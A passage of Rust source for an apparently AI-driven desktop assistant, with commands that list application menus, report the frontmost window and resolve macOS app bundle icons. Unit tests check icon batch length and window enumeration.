    #[cfg(target_os = "windows")]
    let windows = {
        let app_lit = match &app {
            Some(a) if !a.trim().is_empty() => ps_quote(a),
            _ => "$null".to_string(),
        };
        // Expand intermediate items along the path, then collect that menu's item names.
        // path=[] → top-level menu-bar item names.
        format!(
            "{head}\n$root=_root({app});$path={path};\
             if($path.Count -eq 0){{ $c=New-Object System.Windows.Automation.PropertyCondition($AE::ControlTypeProperty,[System.Windows.Automation.ControlType]::MenuItem); \
               $els=$root.FindAll($TS,$c); $o=@(); foreach($e in $els){{ $n=$e.Current.Name; if($n){{ $o+=$n }} }}; @{{level='top';items=($o|Select-Object -Unique)}}|ConvertTo-Json -Compress; return }}\
             $cur=$root; for($i=0;$i -lt $path.Count;$i++){{ $el=_byName $cur $path[$i]; if(-not $el){{ @{{error=('找不到: '+$path[$i])}}|ConvertTo-Json -Compress; return }}; [void](_expand $el); $cur=$el }}\
             $c2=New-Object System.Windows.Automation.PropertyCondition($AE::ControlTypeProperty,[System.Windows.Automation.ControlType]::MenuItem); \
             $kids=$cur.FindAll($TS,$c2); $out=@(); foreach($k in $kids){{ $n=$k.Current.Name; if($n){{ $out+=$n }} }}\
             @{{under=($path -join ' > ');items=($out|Select-Object -Unique)}}|ConvertTo-Json -Compress",
            head = PS_UIA_HEAD,
            app = app_lit,
            path = ps_array(&path)
        )
    };
    #[cfg(not(target_os = "windows"))]
    let windows = String::new();
    run_native(&macos, &windows, 5000)
}

/// What's frontmost right now (app + its front window title).
#[tauri::command]
pub async fn system_frontmost() -> Result<String, String> {
    run_system_call(system_frontmost_inner).await
}

#[cfg_attr(target_os = "linux", allow(unreachable_code))]
fn system_frontmost_inner() -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return lx::frontmost();
    let macos = r##"(function(){
  try {
    var p = Application('System Events').applicationProcesses.whose({ frontmost: true })[0];
    var w = ''; try { w = p.windows[0].name(); } catch (e) {}
    return JSON.stringify({ app: p.name(), window: w });
  } catch (e) { return JSON.stringify({ error: String(e) }); }
})()"##;
    let windows = format!(
        "{fg}\n$ErrorActionPreference='SilentlyContinue';$pp=0;[void][_FG]::GetWindowThreadProcessId([_FG]::GetForegroundWindow(),[ref]$pp);\
         $p=Get-Process -Id $pp;@{{app=$p.Name;window=$p.MainWindowTitle}}|ConvertTo-Json -Compress",
        fg = PS_FG
    );
    run_native(macos, &windows, 3000)
}

#[derive(Debug, Clone)]
struct AppBundleEntry {
    path: std::path::PathBuf,
    stem: String,
    name: String,
    bundle_id: Option<String>,
    icon_file: Option<String>,
}

static APP_ICON_CACHE: std::sync::LazyLock<
    std::sync::Mutex<std::collections::HashMap<(String, u32), Option<String>>>,
> = std::sync::LazyLock::new(|| std::sync::Mutex::new(std::collections::HashMap::new()));

fn extract_xml_plist_string(xml: &str, key: &str) -> Option<String> {
    let needle = format!("<key>{key}</key>");
    let pos = xml.find(&needle)?;
    let rest = &xml[pos + needle.len()..];
    let s_start = rest.find("<string>")?;
    // 只看紧邻该 key 的下一个值，避免越过下一个 <key> 串读到别的字段。
    if let Some(next_key) = rest.find("<key>") {
        if next_key < s_start {
            return None;
        }
    }
    let after = &rest[s_start + "<string>".len()..];
    let s_end = after.find("</string>")?;
    let raw = after[..s_end].trim();
    if raw.is_empty() {
        None
    } else {
        Some(
            raw.replace("&amp;", "&")
                .replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&quot;", "\"")
                .replace("&apos;", "'"),
        )
    }
}

fn read_info_plist_xml(plist_path: &std::path::Path) -> Option<String> {
    let bytes = std::fs::read(plist_path).ok()?;
    if bytes.starts_with(b"bplist") {
        #[cfg(target_os = "macos")]
        {
            let out = crate::process_util::command("plutil")
                .args(["-convert", "xml1", "-o", "-"])
                .arg(plist_path)
                .output()
                .ok()?;
            if out.status.success() {
                return String::from_utf8(out.stdout).ok();
            }
        }
        return None;
    }
    String::from_utf8(bytes).ok()
}

fn inspect_app_bundle(app_path: &std::path::Path) -> Option<AppBundleEntry> {
    let stem = app_path.file_stem()?.to_string_lossy().trim().to_string();
    if stem.is_empty() {
        return None;
    }
    let plist_path = app_path.join("Contents").join("Info.plist");
    let xml = read_info_plist_xml(&plist_path);
    let bundle_id = xml
        .as_deref()
        .and_then(|x| extract_xml_plist_string(x, "CFBundleIdentifier"));
    let display_name = xml
        .as_deref()
        .and_then(|x| {
            extract_xml_plist_string(x, "CFBundleDisplayName")
                .or_else(|| extract_xml_plist_string(x, "CFBundleName"))
        })
        .unwrap_or_else(|| stem.clone());
    let icon_file = xml.as_deref().and_then(|x| {
        extract_xml_plist_string(x, "CFBundleIconFile")
            .or_else(|| extract_xml_plist_string(x, "CFBundleIconName"))
    });
    Some(AppBundleEntry {
        path: app_path.to_path_buf(),
        stem,
        name: display_name,
        bundle_id,
        icon_file,
    })
}

fn discover_app_bundles_in(dirs: &[std::path::PathBuf]) -> Vec<AppBundleEntry> {
    let mut entries = Vec::new();
    let mut seen_paths = std::collections::HashSet::new();
    for dir in dirs {
        let Ok(rd) = std::fs::read_dir(dir) else {
            continue;
        };
        for item in rd.flatten() {
            let p = item.path();
            if !p.is_dir() {
                continue;
            }
            if p.extension().and_then(|e| e.to_str()) == Some("app") {
                if seen_paths.insert(p.clone()) {
                    if let Some(entry) = inspect_app_bundle(&p) {
                        entries.push(entry);
                    }
                }
                continue;
            }
            // 一层子目录（如 /Applications/Utilities、/System/Applications/Utilities）
            let Ok(sub) = std::fs::read_dir(&p) else {
                continue;
            };
            for sub_item in sub.flatten() {
                let sp = sub_item.path();
                if sp.is_dir()
                    && sp.extension().and_then(|e| e.to_str()) == Some("app")
                    && seen_paths.insert(sp.clone())
                {
                    if let Some(entry) = inspect_app_bundle(&sp) {
                        entries.push(entry);
                    }
                }
            }
        }
    }
    entries
}

fn default_app_dirs() -> Vec<std::path::PathBuf> {
    #[cfg(target_os = "macos")]
    {
        let mut dirs = vec![
            std::path::PathBuf::from("/Applications"),
            std::path::PathBuf::from("/System/Applications"),
        ];
        if let Ok(home) = std::env::var("HOME") {
            dirs.push(std::path::PathBuf::from(home).join("Applications"));
        }
        dirs
    }
    #[cfg(not(target_os = "macos"))]
    {
        Vec::new()
    }
}

fn parse_app_icon_query(raw: &serde_json::Value) -> (Vec<String>, Vec<String>) {
    let mut bundles = Vec::new();
    let mut names = Vec::new();
    if let Some(s) = raw.as_str() {
        let trimmed = s.trim();
        if !trimmed.is_empty() {
            if trimmed.contains('.') && !trimmed.contains(' ') {
                bundles.push(trimmed.to_string());
            }
            names.push(trimmed.to_string());
        }
        return (bundles, names);
    }
    if let Some(obj) = raw.as_object() {
        if let Some(arr) = obj.get("bundles").and_then(serde_json::Value::as_array) {
            for item in arr {
                if let Some(s) = item.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                    bundles.push(s.to_string());
                }
            }
        }
        if let Some(arr) = obj.get("names").and_then(serde_json::Value::as_array) {
            for item in arr {
                if let Some(s) = item.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                    names.push(s.to_string());
                }
            }
        }
    }
    (bundles, names)
}

fn normalize_app_name(name: &str) -> String {
    let trimmed = name.trim();
    trimmed
        .strip_suffix(".app")
        .or_else(|| trimmed.strip_suffix(".APP"))
        .unwrap_or(trimmed)
        .trim()
        .to_ascii_lowercase()
}

fn resolve_app_bundle<'a>(
    entries: &'a [AppBundleEntry],
    bundles: &[String],
    names: &[String],
) -> Option<&'a AppBundleEntry> {
    for target in bundles {
        let t = target.trim().to_ascii_lowercase();
        if t.is_empty() {
            continue;
        }
        if let Some(hit) = entries.iter().find(|e| {
            e.bundle_id
                .as_deref()
                .is_some_and(|b| b.eq_ignore_ascii_case(&t))
        }) {
            return Some(hit);
        }
    }
    for target in names {
        let t = normalize_app_name(target);
        if t.is_empty() {
            continue;
        }
        if let Some(hit) = entries.iter().find(|e| {
            normalize_app_name(&e.stem) == t || normalize_app_name(&e.name) == t
        }) {
            return Some(hit);
        }
    }
    None
}

fn find_icon_file(app_path: &std::path::Path, icon_hint: Option<&str>) -> Option<std::path::PathBuf> {
    let res = app_path.join("Contents").join("Resources");
    if !res.is_dir() {
        return None;
    }
    if let Some(hint) = icon_hint.map(str::trim).filter(|s| !s.is_empty()) {
        for cand in [
            res.join(hint),
            res.join(format!("{hint}.icns")),
            res.join(format!("{hint}.png")),
        ] {
            if cand.is_file() {
                return Some(cand);
            }
        }
    }
    if let Ok(rd) = std::fs::read_dir(&res) {
        for item in rd.flatten() {
            let p = item.path();
            if p.is_file() && p.extension().and_then(|e| e.to_str()) == Some("icns") {
                return Some(p);
            }
        }
    }
    None
}

fn render_icon_png_data_url(icon_path: &std::path::Path, size: u32) -> Option<String> {
    use base64::Engine as _;
    let ext = icon_path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    if ext == "png" {
        let bytes = std::fs::read(icon_path).ok()?;
        if bytes.starts_with(b"\x89PNG\r\n\x1a\n") {
            return Some(format!(
                "data:image/png;base64,{}",
                base64::engine::general_purpose::STANDARD.encode(bytes)
            ));
        }
    }
    #[cfg(target_os = "macos")]
    {
        let tmp = std::env::temp_dir().join(format!(
            "openlumind-app-icon-{}.png",
            uuid::Uuid::new_v4().simple()
        ));
        let size_str = size.to_string();
        let status = crate::process_util::command("sips")
            .args(["-s", "format", "png", "-z", &size_str, &size_str])
            .arg(icon_path)
            .arg("--out")
            .arg(&tmp)
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .ok();
        let bytes = if status.is_some_and(|s| s.success()) {
            std::fs::read(&tmp).ok()
        } else {
            None
        };
        let _ = std::fs::remove_file(&tmp);
        if let Some(png) = bytes.filter(|b| b.starts_with(b"\x89PNG\r\n\x1a\n")) {
            return Some(format!(
                "data:image/png;base64,{}",
                base64::engine::general_purpose::STANDARD.encode(png)
            ));
        }
    }
    #[cfg(not(target_os = "macos"))]
    let _ = size;
    None
}

fn resolve_app_icons_in(
    dirs: &[std::path::PathBuf],
    queries: &[serde_json::Value],
    size: u32,
) -> serde_json::Value {
    let clamped = size.clamp(16, 256);
    if queries.is_empty() {
        return serde_json::json!({ "apps": [] });
    }
    let entries = discover_app_bundles_in(dirs);
    let mut out = Vec::with_capacity(queries.len());
    for q in queries {
        let (bundles, names) = parse_app_icon_query(q);
        let Some(hit) = resolve_app_bundle(&entries, &bundles, &names) else {
            out.push(serde_json::Value::Null);
            continue;
        };
        let path_str = hit.path.to_string_lossy().into_owned();
        let cache_key = (path_str.clone(), clamped);
        let icon = if let Ok(guard) = APP_ICON_CACHE.lock() {
            guard.get(&cache_key).cloned()
        } else {
            None
        }
        .unwrap_or_else(|| {
            let rendered = find_icon_file(&hit.path, hit.icon_file.as_deref())
                .and_then(|p| render_icon_png_data_url(&p, clamped));
            if let Ok(mut guard) = APP_ICON_CACHE.lock() {
                if guard.len() > 256 {
                    guard.clear();
                }
                guard.insert(cache_key, rendered.clone());
            }
            rendered
        });
        out.push(serde_json::json!({
            "path": path_str,
            "name": hit.name,
            "bundle": hit.bundle_id,
            "icon": icon,
        }));
    }
    serde_json::json!({ "apps": out })
}

/// 批量解析本机应用路径、Bundle ID 与 PNG 图标（对齐 0.14.31 前端 `yMe` 协议）。
///
/// 以前 `openlumind_compat::app_icons` 无参且返回 `{"icons": []}`，前端校验
/// `Array.isArray(res?.apps) && res.apps.length === req.apps.length` 永远失败，
/// 整批图标退化为 `null`。这里返回与入参 `apps` 等长的 `apps` 数组。
#[tauri::command]
pub async fn app_icons(
    apps: Vec<serde_json::Value>,
    size: Option<u32>,
) -> Result<serde_json::Value, String> {
    let clamped = size.unwrap_or(32).clamp(16, 256);
    tokio::task::spawn_blocking(move || {
        let dirs = default_app_dirs();
        Ok(resolve_app_icons_in(&dirs, &apps, clamped))
    })
    .await
    .map_err(|e| format!("app_icons 任务被中断: {e}"))?
}

#[cfg(test)]
mod tests {
    use super::run_system_call;
    use std::time::{Duration, Instant};

    #[tokio::test(flavor = "current_thread")]
    async fn system_subprocess_wait_does_not_block_async_runtime() {
        let started = Instant::now();
        let blocking = tokio::spawn(run_system_call(|| {
            std::thread::sleep(Duration::from_millis(400));
            Ok("done".to_string())
        }));

        tokio::time::sleep(Duration::from_millis(25)).await;
        assert!(
            started.elapsed() < Duration::from_millis(250),
            "blocking system work stalled the current-thread async runtime"
        );
        assert_eq!(blocking.await.unwrap().unwrap(), "done");
    }

    #[test]
    fn app_icons_resolves_bundle_and_name_and_preserves_batch_length() {
        let root = std::env::temp_dir().join(format!("ol-app-icons-{}", uuid::Uuid::new_v4().simple()));
        let app_dir = root.join("SampleApp.app");
        let res_dir = app_dir.join("Contents").join("Resources");
        std::fs::create_dir_all(&res_dir).unwrap();
        let plist = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
  <key>CFBundleIdentifier</key><string>com.example.SampleApp</string>
  <key>CFBundleDisplayName</key><string>Sample &amp; App</string>
  <key>CFBundleIconFile</key><string>icon.png</string>
</dict></plist>"#;
        std::fs::write(app_dir.join("Contents").join("Info.plist"), plist).unwrap();
        // 最小合法 PNG 头，测试不依赖 sips 也能稳定产出 data:image/png;base64,
        let fake_png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR";
        std::fs::write(res_dir.join("icon.png"), fake_png).unwrap();

        let queries = vec![
            serde_json::json!({"bundles": ["com.example.SampleApp"], "names": []}),
            serde_json::json!({"bundles": [], "names": ["Sample & App"]}),
            serde_json::json!({"bundles": ["com.nonexistent.App"], "names": ["Nope"]}),
        ];
        let out = super::resolve_app_icons_in(&[root.clone()], &queries, 32);
        let arr = out["apps"].as_array().expect("apps must be an array");
        assert_eq!(arr.len(), 3, "返回长度必须与入参严格一致，否则前端整批丢弃");
        assert_eq!(arr[0]["bundle"], "com.example.SampleApp");
        assert_eq!(arr[0]["name"], "Sample & App");
        assert!(arr[0]["icon"].as_str().unwrap().starts_with("data:image/png;base64,"));
        assert_eq!(arr[1]["bundle"], "com.example.SampleApp");
        assert!(arr[2].is_null());

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn app_icons_is_wired_to_sysctl_not_compat_stub() {
        let lib_code: String = include_str!("lib.rs")
            .lines()
            .map(|line| line.split("//").next().unwrap_or(""))
            .collect::<Vec<_>>()
            .join("\n");
        let real_reg = format!("sysctl::{},", "app_icons");
        let old_reg = format!("openlumind_compat::{},", "app_icons");
        assert!(lib_code.contains(&real_reg), "lib.rs 未注册 {real_reg}");
        assert!(!lib_code.contains(&old_reg), "lib.rs 仍指向旧桩 {old_reg}");
    }
}

#[cfg(test)]
mod windows_listing_tests {
    /// 反漂移：`system windows` 在 Windows 上必须真的枚举顶层窗口。
    ///
    /// 原来读的是 `MainWindowTitle`——每个进程只有一个，所以浏览器开五个窗口
    /// 也只列出一个，而这个工具存在的意义就是"列出某个应用的所有窗口"。
    /// 进程名还要求全等，模型拿到的却是界面上的名字（Google Chrome vs chrome）。
    /// 空结果什么都不说，只能换关键词反复试。
    ///
    /// 断言源码：Windows 分支在 mac 上不参与编译。先剥注释——上面这段解释里
    /// 就引用了旧写法（MainWindowTitle），不剥的话断言会被自己喂饱。
    #[test]
    fn listing_an_apps_windows_enumerates_real_windows() {
        let src: String = include_str!("sysctl.rs")
            .lines()
            .filter(|l| {
                let t = l.trim_start();
                !t.starts_with("//") && !t.starts_with("///")
            })
            .collect::<Vec<_>>()
            .join("\n");
        let at = src
            .find("fn system_app_windows_inner")
            .expect("找不到 system_app_windows_inner");
        let body = &src[at..];
        let body = &body[..body.find("\nfn ").unwrap_or(body.len().min(4000))];
        assert!(
            body.contains("EnumWindows"),
            "列窗口没有枚举顶层窗口——MainWindowTitle 每个进程只有一个"
        );
        assert!(
            !body.contains("MainWindowTitle"),
            "还在读 MainWindowTitle"
        );
        assert!(
            body.contains("-like ('*'+$n+'*')"),
            "进程名/标题应该按子串匹配：模型拿到的是界面上的名字，不是进程名"
        );
        assert!(
            body.contains("hint="),
            "空结果必须给出可行的下一步，否则模型只会换关键词反复试"
        );
    }
}
